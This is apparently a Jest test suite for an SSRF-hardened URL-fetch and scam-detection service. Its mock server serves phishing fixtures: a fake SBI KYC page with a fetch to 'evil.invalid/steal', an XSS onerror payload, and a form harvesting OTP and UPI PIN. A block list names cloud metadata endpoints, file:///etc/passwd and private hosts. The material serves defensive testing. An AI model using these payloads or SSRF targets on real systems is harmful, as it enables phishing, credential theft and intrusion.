import http from 'node:http';
import { jest } from '@jest/globals';
import mongoose from 'mongoose';
import request from 'supertest';
import { MongoMemoryServer } from 'mongodb-memory-server';
import { createApp } from '../src/app.js';
import { loadEnv } from '../src/config/env.js';
import {
  captureIsolatedScreenshot,
  extractWebpageEvidence,
  secureFetchWebpage,
  validateAndPinDestination,
  validateRasterImageMagic,
} from '../src/services/urlFetchCore.js';
import { createUrlFetchService } from '../src/services/urlFetchService.js';
import {
  analyzeLexicalUrl,
  createUrlSecurityService,
} from '../src/services/urlSecurityService.js';

function makeTestEnv(overrides = {}) {
  return loadEnv({
    NODE_ENV: 'test',
    PORT: '5095',
    CLIENT_ORIGIN: 'http://localhost:5173',
    MONGODB_URI: 'mongodb://127.0.0.1:27017/bhasha_verify_test',
    MONGODB_TLS: 'false',
    JWT_ACCESS_SECRET: 'url-fetch-test-access-secret-minimum-32-chars',
    JWT_REFRESH_SECRET: 'url-fetch-test-refresh-secret-minimum-32-chars',
    URL_MAX_REDIRECTS: '3',
    URL_FETCH_TIMEOUT_MS: '1500',
    URL_FETCH_MAX_BYTES: '65536',
    URL_FETCH_MAX_TEXT_CHARS: '2000',
    ...overrides,
  });
}

/**
 * Connects requests for synthetic *.test hostnames strictly to a local controlled
 * mock http.Server port while keeping urlFetchCore's full production SSRF checks active.
 */
function createControlledServerTransport(mockServerPort) {
  return ({ parsed, method = 'GET', timeoutMs = 1500, maxBytes = 65536 }) =>
    new Promise((resolve, reject) => {
      let settled = false;
      const doneErr = (err) => {
        if (!settled) {
          settled = true;
          reject(err);
        }
      };
      const doneOk = (val) => {
        if (!settled) {
          settled = true;
          resolve(val);
        }
      };

      const req = http.request(
        {
          host: '127.0.0.1',
          port: mockServerPort,
          path: `${parsed.pathname}${parsed.search}`,
          method,
          headers: {
            'X-Synthetic-Host': parsed.hostname,
            'X-Synthetic-Proto': parsed.protocol,
          },
          timeout: timeoutMs,
        },
        (res) => {
          const status = res.statusCode || 0;
          const headers = res.headers || {};
          if (status >= 300 && status < 400 && headers.location) {
            res.resume();
            return doneOk({ status, headers, body: '', truncated: false });
          }

          const contentLength = Number(headers['content-length'] || 0);
          if (contentLength > maxBytes) {
            req.destroy();
            const err = new Error(`Response exceeded maximum allowed size (${maxBytes} bytes)`);
            err.code = 'RESPONSE_TOO_LARGE';
            err.category = 'unavailable';
            return doneErr(err);
          }

          const chunks = [];
          let total = 0;
          let truncated = false;
          res.on('data', (chunk) => {
            const buf = Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk);
            if (total + buf.length > maxBytes) {
              const rem = Math.max(0, maxBytes - total);
              if (rem > 0) chunks.push(buf.subarray(0, rem));
              truncated = true;
              res.removeAllListeners('data');
              req.destroy();
              return doneOk({
                status,
                headers,
                body: Buffer.concat(chunks).toString('utf8'),
                truncated: true,
              });
            }
            chunks.push(buf);
            total += buf.length;
          });
          res.on('end', () => {
            doneOk({
              status,
              headers,
              body: Buffer.concat(chunks).toString('utf8'),
              truncated,
            });
          });
          res.on('error', (err) => doneErr(err));
        }
      );

      const timer = setTimeout(() => {
        const err = new Error(`Webpage fetch timed out after ${timeoutMs}ms`);
        err.code = 'FETCH_TIMEOUT';
        err.category = 'unavailable';
        req.destroy(err);
      }, timeoutMs);
      req.on('close', () => clearTimeout(timer));
      req.on('error', (err) => doneErr(err));
      req.end();
    });
}

describe('URL Fetch Security, SSRF Guards & Controlled Mock Webpage Tests', () => {
  let mockServer;
  let mockPort;

  beforeAll(async () => {
    mockServer = http.createServer((req, res) => {
      const host = String(req.headers['x-synthetic-host'] || '');
      const urlPath = req.url || '/';

      if (host === 'public-notice.example' && urlPath === '/notice') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html><html><head>
          <title>Annual Holiday Notice</title>
          <meta name="description" content="Branch hours for regional offices.">
          <meta property="og:title" content="Holiday Schedule">
          <meta property="og:description" content="Updated hours">
        </head><body><main><h1>Branch Timing</h1><p>Offices remain open Monday to Friday.</p></main></body></html>`);
        return;
      }

      if (host === 'www.hdfc.bank.in' && urlPath === '/') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html><html><head>
          <title>Personal Banking | HDFC Bank</title>
          <meta name="description" content="Official HDFC Bank portal.">
        </head><body><a href="javascript:void(0)">Menu</a><p>Personal Banking Services.</p></body></html>`);
        return;
      }

      if (host === 'short.example' && urlPath === '/go') {
        res.writeHead(302, { Location: 'https://sbi-kyc-verify.tk/update' });
        res.end();
        return;
      }

      if (host === 'sbi-kyc-verify.tk' && urlPath === '/update') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<html><head><title>SBI Urgent KYC Update</title></head><body>
          <script>window.__hacked = true; fetch('http://evil.invalid/steal');</script>
          <img src=x onerror="alert(1)">
          <h1>Verify Your SBI Account Immediately</h1>
          <p>Update KYC now to avoid account block. Enter OTP and UPI PIN below.</p>
          <form action="https://otp-drop.xyz/collect" method="POST">
            <input type="text" name="otp_code" placeholder="Enter OTP">
            <input type="password" name="upi_pin" placeholder="Enter UPI PIN">
          </form>
          <a href="http://bit.ly/3fake-bank">Quick Help</a>
          <a href="javascript:alert(9)">Bad Link</a>
        </body></html>`);
        return;
      }

      if (host === 'short.example' && urlPath === '/to-private') {
        res.writeHead(302, { Location: 'http://192.168.1.10/router-admin' });
        res.end();
        return;
      }

      if (host === 'short.example' && urlPath === '/to-metadata') {
        res.writeHead(302, { Location: 'http://169.254.169.254/latest/meta-data/' });
        res.end();
        return;
      }

      if (host === 'oversized.example' && urlPath === '/huge') {
        res.writeHead(200, {
          'Content-Type': 'text/html; charset=utf-8',
          'Content-Length': '200000',
        });
        res.end('A'.repeat(200000));
        return;
      }

      if (host === 'stream-large.example' && urlPath === '/chunked') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.write('<html><title>Streamed Notice</title><body>');
        res.end(`${'Word '.repeat(20000)}</body></html>`);
        return;
      }

      if (host === 'slow-server.example' && urlPath === '/hang') {
        setTimeout(() => {
          if (!res.writableEnded) {
            res.writeHead(200, { 'Content-Type': 'text/html' });
            res.end('<title>Too Late</title>');
          }
        }, 2000);
        return;
      }

      if (host === 'malformed.example' && urlPath === '/broken') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<title>Unclosed <b>Alert &amp; Notice</title><div><p>Hello <b>world <script>var x=1;');
        return;
      }

      if (host === 'binary-dl.example' && urlPath === '/payload.exe') {
        res.writeHead(200, { 'Content-Type': 'application/octet-stream' });
        res.end(Buffer.from('MZ\x90\x00\x03\x00\x00\x00'));
        return;
      }

      if (host === 'spoof-html.example' && urlPath === '/fake.apk') {
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(Buffer.from('PK\x03\x04fake-apk-archive-payload'));
        return;
      }

      res.writeHead(404, { 'Content-Type': 'text/html' });
      res.end('<title>Not Found</title>');
    });

    await new Promise((resolve) => {
      mockServer.listen(0, '127.0.0.1', () => {
        mockPort = mockServer.address().port;
        resolve();
      });
    });
  });

  afterAll(async () => {
    await new Promise((resolve) => mockServer.close(resolve));
  });

  test('1. Blocks localhost, private IPv4/IPv6, cloud metadata, internal hostnames, non-HTTP schemes, credentials, and dangerous ports', async () => {
    const blockedUrls = [
      'http://localhost:5000/api/health',
      'http://app.localhost/admin',
      'http://redis:6379/keys',
      'http://127.0.0.1/internal',
      'http://10.0.0.5/secret',
      'http://172.16.4.20/config',
      'http://192.168.1.1/setup',
      'http://100.64.0.10/cgnat',
      'http://169.254.169.254/latest/meta-data/',
      'http://169.254.170.2/v2/credentials/',
      'http://metadata.google.internal/computeMetadata/v1/',
      'http://[::1]/loopback',
      'http://[::ffff:127.0.0.1]/mapped',
      'http://[::ffff:a9fe:a9fe]/latest/meta-data/',
      'http://[::127.0.0.1]/compat',
      'http://[fe80::1]/link-local',
      'http://[fd00:ec2::254]/aws-ipv6-metadata',
      'file:///etc/passwd',
      'ftp://files.example/payload',
      'https://user:pass@public.example/login',
      'https://public.example:27017/mongodb',
    ];

    for (const url of blockedUrls) {
      const res = await secureFetchWebpage(url);
      expect(res.fetchStatus).toBe('blocked');
      expect(res.resolvedUrl).toBeNull();
      expect(res.errorCode).toMatch(/^SSRF_BLOCKED_/);
    }
  });

  test('2. DNS rebinding guard blocks private A/AAAA resolution and mixed public+private DNS responses before connecting', async () => {
    const mixedDns = jest.fn().mockResolvedValue([
      { address: '93.184.216.34', family: 4 },
      { address: '10.0.0.9', family: 4 },
    ]);

    await expect(
      validateAndPinDestination('https://rebind-attacker.example/step', mixedDns)
    ).rejects.toMatchObject({ code: 'SSRF_BLOCKED_DNS_IP' });

    const ipv6UlaDns = jest.fn().mockResolvedValue([
      { address: 'fd12:3456:789a::1', family: 6 },
    ]);
    await expect(
      validateAndPinDestination('https://ipv6-internal.example/', ipv6UlaDns)
    ).rejects.toMatchObject({ code: 'SSRF_BLOCKED_DNS_IP' });
  });

  test('3. Normal public webpage and HTTPS redirect phishing extraction via controlled mock server', async () => {
    const publicDns = jest.fn().mockResolvedValue([{ address: '93.184.216.34', family: 4 }]);
    const transport = createControlledServerTransport(mockPort);
    const svc = createUrlSecurityService(makeTestEnv(), {
      dnsLookup: publicDns,
      httpRequest: transport,
    });

    const benign = await svc.analyzeUrl('https://public-notice.example/notice');
    expect(benign.fetchStatus).toBe('retrieved');
    expect(benign.reputationStatus).toBe('unverified');
    expect(benign.webpage.title).toBe('Annual Holiday Notice');
    expect(benign.webpage.ogTitle).toBe('Holiday Schedule');
    expect(benign.webpage.httpStatus).toBe(200);
    expect(benign.webpage.contentSummary).toContain('Offices remain open Monday to Friday');

    const redirectPhish = await svc.analyzeUrl('http://short.example/go');
    expect(redirectPhish.fetchStatus).toBe('retrieved');
    expect(redirectPhish.reputationStatus).toBe('suspicious');
    expect(redirectPhish.resolvedUrl).toBe('https://sbi-kyc-verify.tk/update');
    expect(redirectPhish.redirectChain).toEqual([
      'http://short.example/go',
      'https://sbi-kyc-verify.tk/update',
    ]);
    expect(redirectPhish.webpage.originalDomain).toBe('short.example');
    expect(redirectPhish.webpage.finalDomain).toBe('sbi-kyc-verify.tk');
    expect(redirectPhish.webpage.contentSummary).not.toContain('__hacked');
    expect(redirectPhish.webpage.embeddedLinks.some((l) => l.url.includes('bit.ly/3fake-bank'))).toBe(true);
    expect(redirectPhish.webpage.embeddedLinks.some((l) => l.reason?.includes('javascript:'))).toBe(true);
    expect(
      redirectPhish.webpage.suspiciousIndicators.some((s) =>
        s.includes('OTP/PIN/KYC input field')
      )
    ).toBe(true);
  });

  test('4. Redirects targeting private IPs or cloud metadata are blocked safely', async () => {
    const publicDns = jest.fn().mockResolvedValue([{ address: '93.184.216.34', family: 4 }]);
    const transport = createControlledServerTransport(mockPort);

    const privRedirect = await secureFetchWebpage('http://short.example/to-private', {
      dnsLookup: publicDns,
      httpRequest: transport,
    });
    expect(privRedirect.fetchStatus).toBe('blocked');
    expect(privRedirect.errorCode).toBe('SSRF_BLOCKED_HOST');

    const metaRedirect = await secureFetchWebpage('http://short.example/to-metadata', {
      dnsLookup: publicDns,
      httpRequest: transport,
    });
    expect(metaRedirect.fetchStatus).toBe('blocked');
    expect(metaRedirect.errorCode).toBe('SSRF_BLOCKED_HOST');
  });

  test('5. Enforces byte size caps, slow-server timeouts, binary/EXE rejection, and malformed HTML resilience', async () => {
    const publicDns = jest.fn().mockResolvedValue([{ address: '93.184.216.34', family: 4 }]);
    const transport = createControlledServerTransport(mockPort);

    const oversized = await secureFetchWebpage('https://oversized.example/huge', {
      dnsLookup: publicDns,
      httpRequest: transport,
      maxBytes: 4096,
    });
    expect(oversized.fetchStatus).toBe('unavailable');
    expect(oversized.errorCode).toBe('RESPONSE_TOO_LARGE');

    const chunkedTrunc = await secureFetchWebpage('https://stream-large.example/chunked', {
      dnsLookup: publicDns,
      httpRequest: transport,
      maxBytes: 2048,
      maxTextChars: 300,
    });
    expect(chunkedTrunc.fetchStatus).toBe('partial');
    expect(chunkedTrunc.webpage.truncated).toBe(true);
    expect(chunkedTrunc.webpage.contentSummary.length).toBeLessThanOrEqual(300);

    const slow = await secureFetchWebpage('https://slow-server.example/hang', {
      dnsLookup: publicDns,
      httpRequest: transport,
      timeoutMs: 250,
    });
    expect(slow.fetchStatus).toBe('unavailable');
    expect(slow.errorCode).toBe('FETCH_TIMEOUT');

    const exeRes = await secureFetchWebpage('https://binary-dl.example/payload.exe', {
      dnsLookup: publicDns,
      httpRequest: transport,
    });
    expect(exeRes.fetchStatus).toBe('unavailable');
    expect(exeRes.errorCode).toBe('UNSUPPORTED_CONTENT_TYPE');

    const apkRes = await secureFetchWebpage('https://spoof-html.example/fake.apk', {
      dnsLookup: publicDns,
      httpRequest: transport,
    });
    expect(apkRes.fetchStatus).toBe('unavailable');
    expect(apkRes.errorCode).toBe('BINARY_FILE_REJECTED');

    const malformed = await secureFetchWebpage('https://malformed.example/broken', {
      dnsLookup: publicDns,
      httpRequest: transport,
    });
    expect(malformed.fetchStatus).toBe('retrieved');
    expect(malformed.webpage.title).toBe('Unclosed Alert & Notice');
    expect(malformed.webpage.contentSummary).toContain('Hello world');
    expect(malformed.webpage.contentSummary).not.toContain('var x=1');

    // Direct HTML extraction sanity check on script/XSS stripping
    const directExtract = extractWebpageEvidence(
      '<title>Test</title><script>evil()</script><p>Safe text</p>',
      {
        finalUrl: 'https://test.example',
        originalDomain: 'test.example',
        finalDomain: 'test.example',
        httpStatus: 200,
        contentType: 'text/html',
      }
    );
    expect(directExtract.webpage.contentSummary).toBe('Safe text');

    // Official RBI .bank.in portal with www. and inert UI javascript:void(0) must not false-trigger
    const hdfcRes = await createUrlSecurityService(makeTestEnv(), {
      dnsLookup: publicDns,
      httpRequest: transport,
    }).analyzeUrl('https://www.hdfc.bank.in/');
    expect(hdfcRes.fetchStatus).toBe('retrieved');
    expect(hdfcRes.reputationStatus).toBe('unverified');
    expect(hdfcRes.riskSignals).toEqual([]);
  });

  test('6. Isolated worker child process enforces SSRF blocks without accessing parent DB or LLM secrets', async () => {
    const svc = createUrlFetchService(
      makeTestEnv({
        URL_FETCH_ISOLATED_WORKER: 'true',
        GEMINI_API_KEY: 'secret-gemini-should-not-leak',
        GROQ_API_KEY: 'secret-groq-should-not-leak',
      })
    );

    const localPortBlocked = await svc.fetchUrlEvidence('http://127.0.0.1:5000/api/health');
    expect(localPortBlocked.fetchStatus).toBe('blocked');
    expect(localPortBlocked.errorCode).toBe('SSRF_BLOCKED_PORT');

    const localHostBlocked = await svc.fetchUrlEvidence('http://127.0.0.1/api/health');
    expect(localHostBlocked.fetchStatus).toBe('blocked');
    expect(localHostBlocked.errorCode).toBe('SSRF_BLOCKED_HOST');

    const metadataBlocked = await svc.fetchUrlEvidence('http://169.254.169.254/latest/meta-data/');
    expect(metadataBlocked.fetchStatus).toBe('blocked');
    expect(metadataBlocked.errorCode).toBe('SSRF_BLOCKED_HOST');
  });

  test('7. Sandboxed screenshot capture enforces raster magic bytes and never captures blocked/SSRF URLs', async () => {
    const pngHeader = Buffer.concat([
      Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
      Buffer.alloc(24, 0x01),
    ]);
    expect(validateRasterImageMagic(pngHeader)).toBe('image/png');
    expect(validateRasterImageMagic(Buffer.from('<svg onload=alert(1)></svg>'))).toBeNull();
    expect(validateRasterImageMagic(Buffer.from('GIF89a\x01\x00\x01\x00'))).toBeNull();

    const binaryMock = jest.fn().mockResolvedValue({
      status: 200,
      headers: {},
      buffer: pngHeader,
    });
    const publicDns = jest.fn().mockResolvedValue([{ address: '93.184.216.34', family: 4 }]);

    const blockedShot = await captureIsolatedScreenshot('http://169.254.169.254/latest/meta-data/', {
      dnsLookup: publicDns,
      binaryRequest: binaryMock,
    });
    expect(blockedShot.ok).toBe(false);
    expect(binaryMock).not.toHaveBeenCalled();

    const validShot = await captureIsolatedScreenshot('https://www.hdfc.bank.in/', {
      dnsLookup: publicDns,
      binaryRequest: binaryMock,
    });
    expect(validShot.ok).toBe(true);
    expect(validShot.mime).toBe('image/png');
    expect(validShot.dataUrl).toMatch(/^data:image\/png;base64,/);

    const transport = createControlledServerTransport(mockPort);
    const pageWithShot = await secureFetchWebpage('https://www.hdfc.bank.in/', {
      dnsLookup: publicDns,
      httpRequest: transport,
      captureScreenshot: true,
      screenshotFetcher: async () => validShot,
    });
    expect(pageWithShot.fetchStatus).toBe('retrieved');
    expect(pageWithShot.webpage.screenshotDataUrl).toBe(validShot.dataUrl);
    expect(pageWithShot.webpage.screenshotProvider).toBe('thum.io');

    // Falls back cleanly from thum.io HTTP 403/429 to microlink.io JPEG capture
    const jpegHeader = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(32, 0x02)]);
    const fallbackBinaryMock = jest.fn().mockImplementation(({ parsed }) => {
      if (parsed.hostname.includes('thum.io')) {
        return Promise.resolve({ status: 403, headers: {}, buffer: Buffer.alloc(0) });
      }
      return Promise.resolve({ status: 200, headers: {}, buffer: jpegHeader });
    });
    const fallbackShot = await captureIsolatedScreenshot('https://www.hdfc.bank.in/', {
      dnsLookup: publicDns,
      binaryRequest: fallbackBinaryMock,
    });
    expect(fallbackShot.ok).toBe(true);
    expect(fallbackShot.provider).toBe('microlink.io');
    expect(fallbackShot.mime).toBe('image/jpeg');
  });
});

describe('Full Scan Pipeline Integration with Retrieved Webpage Evidence', () => {
  let mongoServer;
  let mockServer;
  let mockPort;

  beforeAll(async () => {
    mongoServer = await MongoMemoryServer.create();
    await mongoose.connect(mongoServer.getUri());

    mockServer = http.createServer((req, res) => {
      const host = String(req.headers['x-synthetic-host'] || '');
      if (host === 'sbi-kyc-portal.tk') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<html><head><title>SBI YONO KYC Verification</title></head><body>
          <p>Urgent action required: share your OTP 445566 and UPI PIN immediately at https://collect-scam.xyz/pay</p>
          <form action="https://collect-scam.xyz/submit"><input type="password" name="otp"></form>
        </body></html>`);
        return;
      }
      res.writeHead(404);
      res.end();
    });

    await new Promise((resolve) => {
      mockServer.listen(0, '127.0.0.1', () => {
        mockPort = mockServer.address().port;
        resolve();
      });
    });
  });

  afterAll(async () => {
    await mongoose.disconnect();
    if (mongoServer) await mongoServer.stop();
    if (mockServer) await new Promise((resolve) => mockServer.close(resolve));
  });

  test('Passes retrieved webpage text into LLM prompt with untrusted delimiters and persists redacted urlAnalysis in MongoDB', async () => {
    let capturedPrompt = '';
    const geminiMock = {
      models: {
        generateContent: jest.fn(async ({ contents }) => {
          capturedPrompt = String(contents || '');
          return {
            text: JSON.stringify({
              intent: 'scam',
              scamCategory: 'kyc_fraud',
              urgency: 'high',
              sensitiveRequest: true,
              detectedLanguage: 'en',
              confidence: 0.96,
              explanation: 'Retrieved page impersonates SBI YONO and solicits OTP/UPI PIN.',
            }),
            usageMetadata: { totalTokenCount: 120 },
          };
        }),
      },
    };

    const app = createApp(makeTestEnv(), {
      geminiClient: geminiMock,
      dnsLookup: jest.fn().mockResolvedValue([{ address: '93.184.216.34', family: 4 }]),
      httpRequest: createControlledServerTransport(mockPort),
      httpClient: {
        post: jest.fn().mockResolvedValue({ data: { threats: [], query_status: 'no_results', results: {} } }),
        get: jest.fn().mockResolvedValue({ data: {} }),
      },
    });

    const reg = await request(app).post('/api/auth/register').send({
      fullName: 'URL Integration Tester',
      email: 'urlintegration@example.com',
      password: 'StrongPassword123!',
    });
    const token = reg.body.accessToken;

    const scanRes = await request(app)
      .post('/api/scans/text')
      .set('Authorization', `Bearer ${token}`)
      .send({ message: 'Please review this notice: https://sbi-kyc-portal.tk/check' });

    expect(scanRes.status).toBe(201);
    expect(capturedPrompt).toContain('<UNTRUSTED_WEBPAGE_EVIDENCE>');
    expect(capturedPrompt).toContain('SBI YONO KYC Verification');
    expect(scanRes.body.scan.detectionResult).toBe('Scam');
    expect(scanRes.body.scan.urlAnalysis[0].fetchStatus).toBe('retrieved');
    expect(scanRes.body.scan.urlAnalysis[0].webpage.title).toBe('SBI YONO KYC Verification');
    expect(scanRes.body.scan.urlAnalysis[0].webpage.contentSummary).toContain(
      'OTP [REDACTED_SECRET]'
    );
    expect(scanRes.body.scan.urlAnalysis[0].webpage.contentSummary).not.toContain('445566');
  });

  test('10. Official .bank.in portals, SBI/RBI sister links, and defensive OTP/PIN banners do not false-trigger URL or RAG alarms', async () => {
    const lexical = analyzeLexicalUrl('https://onlinesbi.sbi.bank.in/');
    expect(lexical.isOfficial).toBe(true);
    expect(lexical.lexicalScore).toBe(0);
    expect(lexical.signals).toEqual([]);

    const officialHtml = `
      <!doctype html>
      <html>
        <head><title>State Bank of India</title></head>
        <body>
          <nav>
            <a href="https://www.sbipayments.com/">SBI Payments</a>
            <a href="https://rbiretaildirect.org.in/">RBI Retail Direct</a>
            <a href="https://www.sbigeneral.in/portal/downloads">SBI General</a>
            <a href="https://remit.sbi/">Remit SBI</a>
            <a href="https://www.sbicard.com/">SBI Card</a>
            <a href="/personal/update-kyc">Update KYC</a>
          </nav>
          <p>SBI never asks for confidential information such as PIN and OTP from customers.</p>
          <form action="/retail/login"><input type="password" name="pwd" /></form>
        </body>
      </html>
    `;

    const extracted = extractWebpageEvidence(officialHtml, {
      finalUrl: 'https://onlinesbi.sbi.bank.in/',
      originalDomain: 'onlinesbi.sbi.bank.in',
      finalDomain: 'onlinesbi.sbi.bank.in',
      httpStatus: 200,
      contentType: 'text/html',
    });

    expect(extracted.webpage.embeddedLinks).toEqual([]);
    expect(extracted.webpage.suspiciousIndicators).toEqual([]);

    const safeSbiTransport = async ({ parsed }) => ({
      finalUrl: parsed.toString(),
      redirectChain: [parsed.toString()],
      status: 200,
      headers: { 'content-type': 'text/html; charset=utf-8' },
      body: officialHtml,
      truncated: false,
    });

    const unitVec = Array.from({ length: 16 }, (_, idx) => (idx === 0 ? 1 : 0));
    const geminiMock = {
      models: {
        embedContent: jest.fn(async ({ contents }) => {
          if (Array.isArray(contents)) {
            return { embeddings: contents.map(() => ({ values: unitVec })) };
          }
          return { embeddings: [{ values: unitVec }] };
        }),
        generateContent: jest.fn(async () => ({
          text: JSON.stringify({
            intent: 'safe',
            scamCategory: 'benign',
            urgency: 'low',
            sensitiveRequest: false,
            detectedLanguage: 'en',
            confidence: 0.96,
            explanation: 'Official State Bank of India YONO net-banking portal.',
          }),
          usageMetadata: { totalTokenCount: 90 },
        })),
      },
    };

    const app = createApp(makeTestEnv({ NODE_ENV: 'development', AI_SERVICE_URL: '' }), {
      geminiClient: geminiMock,
      dnsLookup: jest.fn().mockResolvedValue([{ address: '93.184.216.34', family: 4 }]),
      httpRequest: safeSbiTransport,
      httpClient: {
        post: jest.fn().mockResolvedValue({ data: { threats: [], query_status: 'no_results', results: {} } }),
        get: jest.fn().mockResolvedValue({ data: {} }),
      },
    });

    const reg = await request(app).post('/api/auth/register').send({
      fullName: 'Official Bank Tester',
      email: 'officialbank@example.com',
      password: 'StrongPassword123!',
    });

    const res = await request(app)
      .post('/api/scans/text')
      .set('Authorization', `Bearer ${reg.body.accessToken}`)
      .send({ message: 'https://onlinesbi.sbi.bank.in/' });

    expect(res.status).toBe(201);
    expect(res.body.scan.detectionResult).toBe('Safe');
    expect(res.body.scan.riskScore).toBeLessThan(10);
    expect(res.body.scan.urlAnalysis[0].riskSignals).toEqual([]);
    expect(res.body.scan.engineBreakdown.rag.status).toBe('completed');
    expect(res.body.scan.engineBreakdown.rag.score).toBeNull();
    expect(res.body.scan.engineBreakdown.rag.mismatchFlags).toEqual([]);
    expect(res.body.scan.engineBreakdown.rag.evidenceStatus).not.toBe(
      'contradicts_official_advisory'
    );
  });
});

